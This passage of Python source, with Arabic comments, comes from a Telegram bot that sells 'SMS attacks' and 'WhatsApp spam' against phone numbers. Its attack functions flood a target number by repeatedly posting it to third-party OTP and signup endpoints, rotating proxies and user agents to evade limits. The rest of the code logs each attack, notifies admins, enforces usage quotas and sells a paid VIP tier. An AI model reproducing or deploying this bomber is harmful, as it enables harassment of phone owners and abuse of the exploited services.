        result = cursor.fetchone()
        
        if result and not result[0]:
            # الحصول على تفاصيل المكافأة
            cursor.execute('SELECT reward_sms, reward_whatsapp FROM missions WHERE id = ?', (mission_id,))
            mission = cursor.fetchone()
            
            if mission:
                reward_sms, reward_whatsapp = mission
                
                # تحديث المكافأة
                cursor.execute('''
                    UPDATE completed_missions SET reward_claimed = TRUE 
                    WHERE user_id = ? AND mission_id = ?
                ''', (user_id, mission_id))
                
                # منح المكافأة
                self.update_usage(user_id, sms_count=-reward_sms, whatsapp_count=-reward_whatsapp)
                
                self.conn.commit()
                return True
        
        return False

    # دوال إدارة المحظورين
    def ban_user(self, user_id, banned_by, reason=""):
        """حظر مستخدم"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('''
                INSERT OR REPLACE INTO banned_users (user_id, banned_by, ban_reason, ban_date)
                VALUES (?, ?, ?, ?)
            ''', (user_id, banned_by, reason, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
            self.conn.commit()
            banned_users.add(user_id)
            return True
        except Exception as e:
            print(f"{RED}❌ خطأ في حظر المستخدم: {e}{RESET_COLOR}")
            return False
    
    def unban_user(self, user_id):
        """إلغاء حظر مستخدم"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('DELETE FROM banned_users WHERE user_id = ?', (user_id,))
            self.conn.commit()
            banned_users.discard(user_id)
            return cursor.rowcount > 0
        except Exception as e:
            print(f"{RED}❌ خطأ في إلغاء حظر المستخدم: {e}{RESET_COLOR}")
            return False
    
    def ban_number(self, number, banned_by, reason=""):
        """حظر رقم"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('''
                INSERT OR REPLACE INTO banned_numbers (number, banned_by, ban_reason, ban_date)
                VALUES (?, ?, ?, ?)
            ''', (number, banned_by, reason, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
            self.conn.commit()
            banned_numbers.add(number)
            return True
        except Exception as e:
            print(f"{RED}❌ خطأ في حظر الرقم: {e}{RESET_COLOR}")
            return False
    
    def unban_number(self, number):
        """إلغاء حظر رقم"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('DELETE FROM banned_numbers WHERE number = ?', (number,))
            self.conn.commit()
            banned_numbers.discard(number)
            return cursor.rowcount > 0
        except Exception as e:
            print(f"{RED}❌ خطأ في إلغاء حظر الرقم: {e}{RESET_COLOR}")
            return False
    
    def get_banned_users(self):
        """الحصول على قائمة المستخدمين المحظورين"""
        cursor = self.conn.cursor()
        cursor.execute('''
            SELECT bu.user_id, bu.ban_reason, bu.ban_date, u.username, bu.banned_by
            FROM banned_users bu
            LEFT JOIN users u ON bu.user_id = u.user_id
        ''')
        return cursor.fetchall()
    
    def get_banned_numbers(self):
        """الحصول على قائمة الأرقام المحظورة"""
        cursor = self.conn.cursor()
        cursor.execute('SELECT number, ban_reason, ban_date, banned_by FROM banned_numbers')
        return cursor.fetchall()
    
    def is_user_banned(self, user_id):
        """التحقق إذا كان المستخدم محظور"""
        return user_id in banned_users
    
    def is_number_banned(self, number):
        """التحقق إذا كان الرقم محظور"""
        return number in banned_numbers

    # دوال تسجيل الهجمات
    def log_sms_attack(self, user_id, target_number, sms_count, success_count, failure_count, start_time, end_time, duration):
        """تسجيل هجوم SMS"""
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT INTO sms_attacks 
            (user_id, target_number, sms_count, success_count, failure_count, start_time, end_time, duration)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (user_id, target_number, sms_count, success_count, failure_count, start_time, end_time, duration))
        self.conn.commit()
    
    def log_whatsapp_attack(self, user_id, target_number, spam_count, success_count, failure_count, start_time, end_time, duration):
        """تسجيل هجوم واتساب"""
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT INTO whatsapp_attacks 
            (user_id, target_number, spam_count, success_count, failure_count, start_time, end_time, duration)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?)
        ''', (user_id, target_number, spam_count, success_count, failure_count, start_time, end_time, duration))
        self.conn.commit()
    
    def get_recent_attacks(self, limit=10):
        """الحصول على أحدث الهجمات"""
        cursor = self.conn.cursor()
        
        # الحصول على هجمات SMS
        cursor.execute('''
            SELECT 'SMS' as type, sa.*, u.username 
            FROM sms_attacks sa 
            LEFT JOIN users u ON sa.user_id = u.user_id 
            ORDER BY sa.start_time DESC LIMIT ?
        ''', (limit,))
        sms_attacks = cursor.fetchall()
        
        # الحصول على هجمات واتساب
        cursor.execute('''
            SELECT 'WhatsApp' as type, wa.*, u.username 
            FROM whatsapp_attacks wa 
            LEFT JOIN users u ON wa.user_id = u.user_id 
            ORDER BY wa.start_time DESC LIMIT ?
        ''', (limit,))
        whatsapp_attacks = cursor.fetchall()
        
        return sms_attacks + whatsapp_attacks

    # دالة نسخ قاعدة البيانات
    def backup_database(self):
        """إنشاء نسخة احتياطية من قاعدة البيانات"""
        try:
            if self.db_type == 'sqlite':
                # نسخ ملف SQLite
                backup_path = f"database/backup_{datetime.now().strftime('%Y%m%d_%H%M%S')}.db"
                import shutil
                shutil.copy2(self.db_path, backup_path)
                return backup_path
            else:
                # لـ PostgreSQL، نحتاج إلى طريقة مختلفة
                return "Backup functionality for PostgreSQL needs to be implemented"
        except Exception as e:
            print(f"{RED}❌ خطأ في نسخ قاعدة البيانات: {e}{RESET_COLOR}")
            return None

# تهيئة قاعدة البيانات
db = Database()

# إضافة الأدمن إذا لم يكن موجود
for admin_id in ADMIN_IDS:
    if not db.get_user(admin_id):
        db.add_user(admin_id, "Admin", is_admin=True)
    else:
        # تأكد من أن الأدمن معلم كأدمن
        cursor = db.conn.cursor()
        cursor.execute('UPDATE users SET is_admin = TRUE WHERE user_id = ?', (admin_id,))
        db.conn.commit()

# ========== الدوال الأساسية ==========
def check_subscription(chat_id):
    """التحقق من اشتراك المستخدم في القناة"""
    try:
        member = bot.get_chat_member(CHANNEL_USERNAME, chat_id)
        return member.status in ['member', 'administrator', 'creator']
    except:
        return False

def generate_referral_code(user_id):
    """إنشاء كود دعوة فريد"""
    import hashlib
    code = hashlib.md5(f"{user_id}{datetime.now()}".encode()).hexdigest()[:8].upper()
    return code

def is_admin(user_id):
    """التحقق إذا كان المستخدم أدمن"""
    return user_id in ADMIN_IDS or db.is_admin(user_id)

def get_next_reset_time():
    """الحصول على وقت إعادة التعيين"""
    now = datetime.now()
    next_reset = now + timedelta(days=1)
    next_reset = next_reset.replace(hour=0, minute=0, second=0, microsecond=0)
    time_left = next_reset - now
    
    hours = time_left.seconds // 3600
    minutes = (time_left.seconds % 3600) // 60
    return f"{hours} ساعة {minutes} دقيقة"

def notify_admins_about_attack(attack_info):
    """إرسال إشعار للأدمن عن الهجوم"""
    for admin_id in ADMIN_IDS:
        try:
            safe_send_message(admin_id, attack_info, parse_mode='Markdown')
        except Exception as e:
            print(f"{RED}❌ خطأ في إرسال إشعار للأدمن {admin_id}: {e}{RESET_COLOR}")

# ========== دوال الهجمات ==========
def send_sms_attack(chat_id, number, sms_count, user_id=None):
    """دالة لإرسال هجمات SMS"""
    # التحقق إذا كان الرقم محظور
    if db.is_number_banned(number):
        if chat_id != "terminal":
            bot.send_message(chat_id, f"❌ الرقم {number} محظور ولا يمكن الهجوم عليه!")
        else:
            print(f"{RED}❌ الرقم {number} محظور!{RESET_COLOR}")
        return
    
    url = "https://api.twistmena.com/music/Dlogin/sendCode"
    payload = json.dumps({"dial": f"2{number}"})
    
    success_count = 0
    failure_count = 0
    start_time = datetime.now()
    
    if chat_id != "terminal":
        bot.send_message(chat_id, f"🚀 بدء هجوم SMS على الرقم: {number}\n📱 عدد الرسائل: {sms_count}")
    else:
        print(f"{GREEN}🚀 بدء الإرسال إلى الرقم: {number}{RESET_COLOR}")
        print(f"{YELLOW}📱 عدد الرسائل: {sms_count}{RESET_COLOR}")
        print(f"{CYAN}⏳ جاري الإرسال...{RESET_COLOR}")
    
    for i in range(int(sms_count)):
        if chat_id != "terminal":
            # التحقق من الجلسة النشطة من قاعدة البيانات
            active_session = db.get_active_session(chat_id)
            if not active_session or not active_session.get('active', True):
                break
            
        proxy = random.choice(proxies)  
        user_agent = random.choice(user_agents)
            
        headers = {
            'User-Agent': user_agent,
            'Accept': "application/json",
            'Accept-Encoding': "gzip",
            'Content-Type': "application/json",
            'app_version': "10.10.10",
            'device_token': "",
            'appversion': "10.10.10",
            'channel': "mobileapp",
            'access-token': "",
            'platform': "android",
            'accept-language': "ar",
        }

        try:
            response = requests.post(url, data=payload, headers=headers, proxies=proxy, timeout=5)
            if response.status_code == 200:
                success_count += 1
            else:
                failure_count += 1
        except:
            failure_count += 1

        if (i + 1) % 10 == 0 and chat_id != "terminal":
            progress = f"📊 التقدم: {i+1}/{sms_count}\n✅ ناجح: {success_count}\n❌ فاشل: {failure_count}"
            bot.send_message(chat_id, progress)
        elif (i + 1) % 10 == 0:
            print(f"{YELLOW}📊 التقدم: {i+1}/{sms_count}{RESET_COLOR}")

        time.sleep(0.1)

    # تحديث الاستخدام في قاعدة البيانات فقط إذا كان user_id موجود
    if user_id and user_id != "terminal":
        db.update_usage(user_id, sms_count=int(sms_count))

    # حذف الجلسة النشطة بعد الانتهاء
    if chat_id != "terminal":
        db.delete_active_session(chat_id)

    end_time = datetime.now()
    duration = end_time - start_time
    
    # تسجيل الهجوم في قاعدة البيانات
    if user_id and user_id != "terminal":
        db.log_sms_attack(user_id, number, sms_count, success_count, failure_count, 
                         start_time.strftime('%Y-%m-%d %H:%M:%S'), 
                         end_time.strftime('%Y-%m-%d %H:%M:%S'), 
                         str(duration))
    
    result_message = f"""
🎯 اكتمل الإرسال!

📊 النتائج النهائية:
├ الرقم المستهدف: {number}
├ إجمالي الطلبات: {sms_count}
├ ✅ الرسائل الناجحة: {success_count}
├ ❌ الرسائل الفاشلة: {failure_count}
├ ⏰ المدة: {duration}
└ 📅 وقت الانتهاء: {end_time.strftime('%Y-%m-%d %H:%M:%S')}

Bot by : t.me/m/iA3UAKzdNzhk
    """
    
    if chat_id != "terminal":
        bot.send_message(chat_id, result_message)
        
        # إرسال إشعار للأدمن
        user_info = db.get_user(user_id)
        username = user_info[1] if user_info else "مستخدم"
        attack_notification = f"""
🚨 *هجوم SMS جديد*

👤 *المستخدم:*
├ الاسم: {username}
├ اليوزر: @{username if username != 'مستخدم' else 'لا يوجد'}
├ الايدي: `{user_id}`
└ الرابط: [اضغط للدردشة](tg://user?id={user_id})

📊 *تفاصيل الهجوم:*
├ الرقم: `{number}`
├ العدد: {sms_count}
├ الناجح: {success_count}
├ الفاشل: {failure_count}
└ المدة: {duration}

⏰ *الوقت:* {end_time.strftime('%Y-%m-%d %H:%M:%S')}
"""
        notify_admins_about_attack(attack_notification)
    else:
        print(f"{CYAN}{result_message}{RESET_COLOR}")

def send_whatsapp_spam(chat_id, number, spam_count, user_id=None):
    """دالة لإرسال هجمات واتساب"""
    # التحقق إذا كان الرقم محظور
    if db.is_number_banned(number):
        if chat_id != "terminal":
            bot.send_message(chat_id, f"❌ الرقم {number} محظور ولا يمكن الهجوم عليه!")
        else:
            print(f"{RED}❌ الرقم {number} محظور!{RESET_COLOR}")
        return
    
    success_count = 0
    failure_count = 0
    start_time = datetime.now()
    
    if chat_id != "terminal":
        bot.send_message(chat_id, f"🚀 بدء هجوم واتساب على الرقم: {number}\n📱 عدد الرسائل: {spam_count}")
    else:
        print(f"{GREEN}🚀 بدء إسبام واتساب على الرقم: {number}{RESET_COLOR}")
        print(f"{YELLOW}📱 عدد الرسائل: {spam_count}{RESET_COLOR}")
        print(f"{CYAN}⏳ جاري الإرسال...{RESET_COLOR}")
    
    for i in range(int(spam_count)):
        if chat_id != "terminal":
            # التحقق من الجلسة النشطة من قاعدة البيانات
            active_session = db.get_active_session(chat_id)
            if not active_session or not active_session.get('active', True):
                break
            
        headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/json',
            'origin': 'https://abwaab.com',
            'platform': 'web',
            'user-agent': 'Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36 Edg/139.0.0.0',
            'x-trace-id': 'guest_user:4a673fb4-cd37-476b-bff6-4056f9d7f5c8',
        }

        clean_number = number.strip()
        if not clean_number.startswith('+'):
            clean_number = '+' + clean_number

        json_data = {
            'language': 'ar',
            'password': 'Aasf5ft',
            'country': '',
            'phone': clean_number,
            'platform': 'web',
            'data': {'Language': 'ar',},
            'channel': 'whatsapp',
        }

        try:
            response = requests.post('https://gw.abgateway.com/student/whatsapp/signup', headers=headers, json=json_data)
            if response.status_code == 200:
                success_count += 1
            else:
                failure_count += 1
        except:
            failure_count += 1

        if (i + 1) % 5 == 0 and chat_id != "terminal":
            progress = f"📊 التقدم: {i+1}/{spam_count}\n✅ ناجح: {success_count}\n❌ فاشل: {failure_count}"
            bot.send_message(chat_id, progress)
        elif (i + 1) % 5 == 0:
            print(f"{YELLOW}📊 التقدم: {i+1}/{spam_count}{RESET_COLOR}")

        time.sleep(1)

    # تحديث الاستخدام في قاعدة البيانات فقط إذا كان user_id موجود
    if user_id and user_id != "terminal":
        db.update_usage(user_id, whatsapp_count=int(spam_count))

    # حذف الجلسة النشطة بعد الانتهاء
    if chat_id != "terminal":
        db.delete_active_session(chat_id)

    end_time = datetime.now()
    duration = end_time - start_time
    
    # تسجيل الهجوم في قاعدة البيانات
    if user_id and user_id != "terminal":
        db.log_whatsapp_attack(user_id, number, spam_count, success_count, failure_count, 
                              start_time.strftime('%Y-%m-%d %H:%M:%S'), 
                              end_time.strftime('%Y-%m-%d %H:%M:%S'), 
                              str(duration))
    
    result_message = f"""
🎯 اكتمل إسبام واتساب!

📊 النتائج النهائية:
├ الرقم المستهدف: {number}
├ الرقم المرسل: {clean_number}
├ إجمالي الطلبات: {spam_count}
├ ✅ الرسائل الناجحة: {success_count}
├ ❌ الرسائل الفاشلة: {failure_count}
├ ⏰ المدة: {duration}
└ 📅 وقت الانتهاء: {end_time.strftime('%Y-%m-%d %H:%M:%S')}

Bot by : t.me/m/iA3UAKzdNzhk
    """
    
    if chat_id != "terminal":
        bot.send_message(chat_id, result_message)
        
        # إرسال إشعار للأدمن
        user_info = db.get_user(user_id)
        username = user_info[1] if user_info else "مستخدم"
        attack_notification = f"""
🚨 *هجوم واتساب جديد*

👤 *المستخدم:*
├ الاسم: {username}
├ اليوزر: @{username if username != 'مستخدم' else 'لا يوجد'}
├ الايدي: `{user_id}`
└ الرابط: [اضغط للدردشة](tg://user?id={user_id})

📊 *تفاصيل الهجوم:*
├ الرقم: `{number}`
├ العدد: {spam_count}
├ الناجح: {success_count}
├ الفاشل: {failure_count}
└ المدة: {duration}

⏰ *الوقت:* {end_time.strftime('%Y-%m-%d %H:%M:%S')}
"""
        notify_admins_about_attack(attack_notification)
    else:
        print(f"{CYAN}{result_message}{RESET_COLOR}")

# ========== نظام البوت الرئيسي ==========
@bot.message_handler(commands=['stats'])
def show_stats(message):
    """عرض إحصائيات النظام (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    # إحصائيات النظام
    cursor = db.conn.cursor()
    
    # إجمالي المستخدمين
    cursor.execute('SELECT COUNT(*) FROM users')
    total_users = cursor.fetchone()[0]
    
    # المستخدمين النشطين اليوم
    cursor.execute('SELECT COUNT(*) FROM users WHERE date(last_reset_date) = date("now")')
    active_today = cursor.fetchone()[0]
    
    # إحصائيات المستويات
    cursor.execute('SELECT user_level, COUNT(*) FROM users GROUP BY user_level')
    level_stats = cursor.fetchall()
    
    # إجمالي الرسائل المرسلة اليوم
    cursor.execute('SELECT SUM(daily_sms_used), SUM(daily_whatsapp_used) FROM users')
    usage = cursor.fetchone()
    total_sms_today = usage[0] or 0
    total_whatsapp_today = usage[1] or 0
    
    # إجمالي الرسائل المرسلة
    cursor.execute('SELECT SUM(total_sms_sent), SUM(total_whatsapp_sent) FROM users')
    total_usage = cursor.fetchone()
    total_sms_all = total_usage[0] or 0
    total_whatsapp_all = total_usage[1] or 0
    
    # إجمالي الدعوات
    cursor.execute('SELECT SUM(total_referrals) FROM users')
    total_referrals = cursor.fetchone()[0] or 0
    
    # المهام النشطة
    cursor.execute('SELECT COUNT(*) FROM missions WHERE is_active = 1')
    active_missions = cursor.fetchone()[0]
    
    # روابط MSC النشطة
    cursor.execute('SELECT COUNT(*) FROM msc_links WHERE is_active = 1')
    active_msc_links = cursor.fetchone()[0]
    
    # المستخدمين المحظورين
    cursor.execute('SELECT COUNT(*) FROM banned_users')
    banned_users_count = cursor.fetchone()[0]
    
    # الأرقام المحظورة
    cursor.execute('SELECT COUNT(*) FROM banned_numbers')
    banned_numbers_count = cursor.fetchone()[0]
    
    stats_text = f"""
📊 *إحصائيات النظام - لوحة الأدمن*

👥 *المستخدمين:*
├ إجمالي المستخدمين: {total_users}
├ النشطين اليوم: {active_today}
└ إجمالي الدعوات: {total_referrals}

🎯 *المستويات:*
"""
    for level, count in level_stats:
        stats_text += f"├ {level.upper()}: {count} مستخدم\n"
    
    stats_text += f"""
📨 *الرسائل اليوم:*
├ SMS مرسل: {total_sms_today}
├ واتساب مرسل: {total_whatsapp_today}

📈 *إحصائيات عامة:*
├ إجمالي SMS: {total_sms_all}
├ إجمالي واتساب: {total_whatsapp_all}
├ المهام النشطة: {active_missions}
├ روابط MSC: {active_msc_links}
├ مستخدمين محظورين: {banned_users_count}
└ أرقام محظورة: {banned_numbers_count}

⚡️ *النظام:*
├ الهجمات النشطة: {len([s for s in db.conn.execute('SELECT * FROM active_sessions')])}
├ حالة البوت: 🟢 نشط
└ السيرفر: {current_master}
"""
    
    safe_send_message(chat_id, stats_text, parse_mode='Markdown')

@bot.message_handler(commands=['broadcast'])
def start_broadcast(message):
    """بدء بث رسالة لجميع المستخدمين (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "📢 أدخل الرسالة التي تريد بثها لجميع المستخدمين:")
    bot.register_next_step_handler(msg, process_broadcast_message)

def process_broadcast_message(message):
    """معالجة رسالة البث"""
    chat_id = message.chat.id
    broadcast_text = message.text
    
    if not is_admin(chat_id):
        return
    
    # حفظ الرسالة في الجلسة
    user_sessions[chat_id] = {'broadcast_text': broadcast_text}
    
    markup = types.InlineKeyboardMarkup()
    confirm_button = types.InlineKeyboardButton("✅ نعم، أبث الرسالة", callback_data="confirm_broadcast")
    cancel_button = types.InlineKeyboardButton("❌ إلغاء", callback_data="cancel_broadcast")
    markup.add(confirm_button, cancel_button)
    
    preview_text = f"""
📋 *معاينة رسالة البث:*

{broadcast_text}

---
⏰ *سيتم إرسال هذه الرسالة لجميع المستخدمين.*
✅ *عدد المستخدمين المستهدفين:* {len(db.conn.execute('SELECT user_id FROM users').fetchall())}
"""
    
    safe_send_message(chat_id, preview_text, parse_mode='Markdown', reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data == "confirm_broadcast")
def confirm_broadcast(call):
    """تأكيد البث"""
    chat_id = call.message.chat.id
    
    if not is_admin(chat_id):
        bot.answer_callback_query(call.id, "❌ غير مصرح!")
        return
    
    broadcast_data = user_sessions.get(chat_id, {})
    broadcast_text = broadcast_data.get('broadcast_text', '')
    
    if not broadcast_text:
        bot.answer_callback_query(call.id, "❌ لا توجد رسالة للبث!")
        return
    
    # الحصول على جميع المستخدمين
    cursor = db.conn.cursor()
    cursor.execute('SELECT user_id FROM users')
    all_users = cursor.fetchall()
    
    bot.answer_callback_query(call.id, "🚀 بدء البث...")
    safe_send_message(chat_id, f"🚀 بدء بث الرسالة لـ {len(all_users)} مستخدم...")
    
    success_count = 0
    fail_count = 0
    
    for user in all_users:
        user_id = user[0]
        try:
            safe_send_message(user_id, f"\n\n{broadcast_text}")
            success_count += 1
            time.sleep(0.1)  # تجنب rate limits
        except:
            fail_count += 1
    
    # نتائج البث
    result_text = f"""
✅ *تم الانتهاء من البث!*

📊 *النتائج:*
├ ✅ تم الإرسال بنجاح: {success_count}
├ ❌ فشل الإرسال: {fail_count}
└ 📨 إجمالي المستهدفين: {len(all_users)}

💡 *ملاحظة:* الفشل في الإرسال قد يكون بسبب:
• حظر المستخدم للبوت
• عدم تفعيل المستخدم للبوت
"""
    
    safe_send_message(chat_id, result_text, parse_mode='Markdown')
    
    # تنظيف الجلسة
    if chat_id in user_sessions:
        del user_sessions[chat_id]

@bot.callback_query_handler(func=lambda call: call.data == "cancel_broadcast")
def cancel_broadcast(call):
    """إلغاء البث"""
    chat_id = call.message.chat.id
    
    if chat_id in user_sessions:
        del user_sessions[chat_id]
    
    bot.answer_callback_query(call.id, "❌ تم إلغاء البث")
    safe_send_message(chat_id, "❌ تم إلغاء عملية البث.")

@bot.message_handler(commands=['admin'])
def admin_panel(message):
    """لوحة تحكم الأدمن"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    admin_text = """
👑 *لوحة تحكم الأدمن*

📊 *الإحصائيات:*
/stats - عرض إحصائيات النظام
/recent_attacks - آخر الهجمات

📢 *الإدارة:*
/broadcast - بث رسالة للمستخدمين
/addmission - إضافة مهمة جديدة
/deletemission - حذف مهمة

🔧 *إدارة المحظورين:*
/banuser - حظر مستخدم
/unbanuser - إلغاء حظر مستخدم
/bannumber - حظر رقم
/unnumber - إلغاء حظر رقم
/bannedlist - قائمة المحظورين

🎁 *النظام:*
/msc - إنشاء رابط MSC
/backup - نسخ قاعدة البيانات

⚙️ *الأدوات:*
/help - المساعدة
"""
    
    safe_send_message(chat_id, admin_text, parse_mode='Markdown')

# ========== نظام المستويات ==========
@bot.message_handler(commands=['upgrade'])
def upgrade_user(message):
    """ترقية المستخدم إلى VIP"""
    chat_id = message.chat.id
    
    user_info = db.get_user(chat_id)
    if not user_info:
        safe_send_message(chat_id, "❌ لم يتم العثور على بياناتك!")
        return
    
    current_level = db.get_user_level(chat_id)
    
    if current_level == 'vip':
        safe_send_message(chat_id, "🎉 أنت بالفعل مستخدم VIP!")
        return
    
    referral_info = db.get_referral_info(chat_id)
    referrals_count = referral_info['referrals_count']
    required_referrals = USER_LEVELS['vip']['referrals_required']
    
    upgrade_text = f"""
🎯 *ترقية إلى مستوى VIP*

📊 *مميزات VIP:*
├ 📨 {USER_LEVELS['vip']['daily_sms_limit']} رسالة SMS يومياً
├ 💬 {USER_LEVELS['vip']['daily_whatsapp_limit']} رسالة واتساب
├ 🔢 {USER_LEVELS['vip']['per_number_hourly_limit']} رسالة لكل رقم في الساعة
├ 🎁 {USER_LEVELS['vip']['referral_bonus']} رسالة لكل دعوة
└ ⚡️ أولوية في الخدمة

🛒 *طرق الترقية:*
1. الدفع: ${USER_LEVELS['vip']['monthly_price']} شهرياً
2. الدعوات: {required_referrals} دعوة

📈 *إحصائياتك:*
├ دعواتك الحالية: {referrals_count}/{required_referrals}
└ المتبقي: {required_referrals - referrals_count} دعوة

💳 *للدفع:* راسل الأدمن @MsForextrading9
"""
    
    markup = types.InlineKeyboardMarkup()
    
    if referrals_count >= required_referrals:
        upgrade_button = types.InlineKeyboardButton("🆙 ترقية بالدعوات", callback_data="upgrade_referral")
        markup.add(upgrade_button)
    
    contact_button = types.InlineKeyboardButton("📞 تواصل مع الأدمن", url="https://t.me/MsForextrading9")
    markup.add(contact_button)
    
    safe_send_message(chat_id, upgrade_text, parse_mode='Markdown', reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data == "upgrade_referral")
def upgrade_by_referral(call):
    """الترقية عن طريق الدعوات"""
    chat_id = call.message.chat.id
    
    if db.upgrade_to_vip(chat_id, 'referrals'):
        bot.answer_callback_query(call.id, "✅ تمت الترقية إلى VIP بنجاح!")
        
        # إرسال رسالة تأكيد
        vip_info = f"""
🎉 *مبروك! تمت ترقيتك إلى VIP*

📊 *مميزاتك الجديدة:*
├ 📨 {USER_LEVELS['vip']['daily_sms_limit']} رسالة SMS يومياً
├ 💬 {USER_LEVELS['vip']['daily_whatsapp_limit']} رسالة واتساب
├ 🔢 {USER_LEVELS['vip']['per_number_hourly_limit']} رسالة لكل رقم في الساعة
├ 🎁 {USER_LEVELS['vip']['referral_bonus']} رسالة لكل دعوة
└ ⚡️ أولوية في الخدمة

⏰ *مدة الاشتراك:* 30 يوم
📅 *تاريخ الانتهاء:* {(datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d')}

استمتع بمميزات VIP! 🚀
"""
        safe_send_message(chat_id, vip_info, parse_mode='Markdown')
    else:
        bot.answer_callback_query(call.id, "❌ لم تستوفي شروط الترقية!")

# ========== إدارة المحظورين ==========
@bot.message_handler(commands=['banuser'])
def ban_user_command(message):
    """حظر مستخدم (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "👤 أرسل ID المستخدم الذي تريد حظره:")
    bot.register_next_step_handler(msg, process_ban_user)

def process_ban_user(message):
    """معالجة حظر المستخدم"""
    chat_id = message.chat.id
    target_user_id = message.text.strip()
    
    if not target_user_id.isdigit():
        safe_send_message(chat_id, "❌ ID المستخدم يجب أن يكون رقماً!")
        return
    
    target_user_id = int(target_user_id)
    
    # التحقق إذا كان المستخدم موجود
    user_info = db.get_user(target_user_id)
    if not user_info:
        safe_send_message(chat_id, "❌ المستخدم غير موجود!")
        return
    
    # حفظ في الجلسة
    user_sessions[chat_id] = {'ban_user_id': target_user_id}
    
    msg = bot.send_message(chat_id, "📝 أرسل سبب الحظر (اختياري):")
    bot.register_next_step_handler(msg, process_ban_reason)

def process_ban_reason(message):
    """معالجة سبب الحظر"""
    chat_id = message.chat.id
    reason = message.text.strip()
    
    ban_data = user_sessions.get(chat_id, {})
    target_user_id = ban_data.get('ban_user_id')
    
    if not target_user_id:
        safe_send_message(chat_id, "❌ حدث خطأ في البيانات!")
        return
    
    if db.ban_user(target_user_id, chat_id, reason):
        safe_send_message(chat_id, f"✅ تم حظر المستخدم {target_user_id} بنجاح!")
        
        # إرسال رسالة للمستخدم المحظور
        try:
            ban_notification = f"""
🚫 *لقد تم حظرك من استخدام البوت*

📋 *السبب:* {reason or 'غير محدد'}
📅 *التاريخ:* {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

ℹ️ للاستفسار، راسل الأدمن: @MsForextrading9
"""
            safe_send_message(target_user_id, ban_notification, parse_mode='Markdown')
        except:
            pass
    else:
        safe_send_message(chat_id, "❌ فشل في حظر المستخدم!")
    
    # تنظيف الجلسة
    if chat_id in user_sessions:
        del user_sessions[chat_id]

@bot.message_handler(commands=['unbanuser'])
def unban_user_command(message):
    """إلغاء حظر مستخدم (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "👤 أرسل ID المستخدم الذي تريد إلغاء حظره:")
    bot.register_next_step_handler(msg, process_unban_user)

def process_unban_user(message):
    """معالجة إلغاء حظر المستخدم"""
    chat_id = message.chat.id
    target_user_id = message.text.strip()
    
    if not target_user_id.isdigit():
        safe_send_message(chat_id, "❌ ID المستخدم يجب أن يكون رقماً!")
        return
    
    target_user_id = int(target_user_id)
    
    if db.unban_user(target_user_id):
        safe_send_message(chat_id, f"✅ تم إلغاء حظر المستخدم {target_user_id} بنجاح!")
        
        # إرسال رسالة للمستخدم
        try:
            unban_notification = f"""
✅ *تم إلغاء حظرك من البوت*

🎉 يمكنك الآن استخدام البوت مرة أخرى.
📅 التاريخ: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}

مرحباً بك مرة أخرى! 🚀
"""
            safe_send_message(target_user_id, unban_notification, parse_mode='Markdown')
        except:
            pass
    else:
        safe_send_message(chat_id, "❌ المستخدم غير محظور أو حدث خطأ!")

@bot.message_handler(commands=['bannumber'])
def ban_number_command(message):
    """حظر رقم (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "📱 أرسل الرقم الذي تريد حظره:")
    bot.register_next_step_handler(msg, process_ban_number)

def process_ban_number(message):
    """معالجة حظر الرقم"""
    chat_id = message.chat.id
    number = message.text.strip()
    
    # حفظ في الجلسة
    user_sessions[chat_id] = {'ban_number': number}
    
    msg = bot.send_message(chat_id, "📝 أرسل سبب الحظر (اختياري):")
    bot.register_next_step_handler(msg, process_ban_number_reason)

def process_ban_number_reason(message):
    """معالجة سبب حظر الرقم"""
    chat_id = message.chat.id
    reason = message.text.strip()
    
    ban_data = user_sessions.get(chat_id, {})
    number = ban_data.get('ban_number')
    
    if not number:
        safe_send_message(chat_id, "❌ حدث خطأ في البيانات!")
        return
    
    if db.ban_number(number, chat_id, reason):
        safe_send_message(chat_id, f"✅ تم حظر الرقم {number} بنجاح!")
    else:
        safe_send_message(chat_id, "❌ فشل في حظر الرقم!")
    
    # تنظيف الجلسة
    if chat_id in user_sessions:
        del user_sessions[chat_id]

@bot.message_handler(commands=['unnumber'])
def unban_number_command(message):
    """إلغاء حظر رقم (للأدمن فقط)"""
    chat_id = message.chat.id
    
    if not is_admin(chat_id):
        safe_send_message(chat_id, "❌ هذا الأمر متاح للأدمن فقط!")
        return
    
    msg = bot.send_message(chat_id, "📱 أرسل الرقم الذي تريد إلغاء حظره:")
    bot.register_next_step_handler(msg, process_unban_number)

def process_unban_number(message):
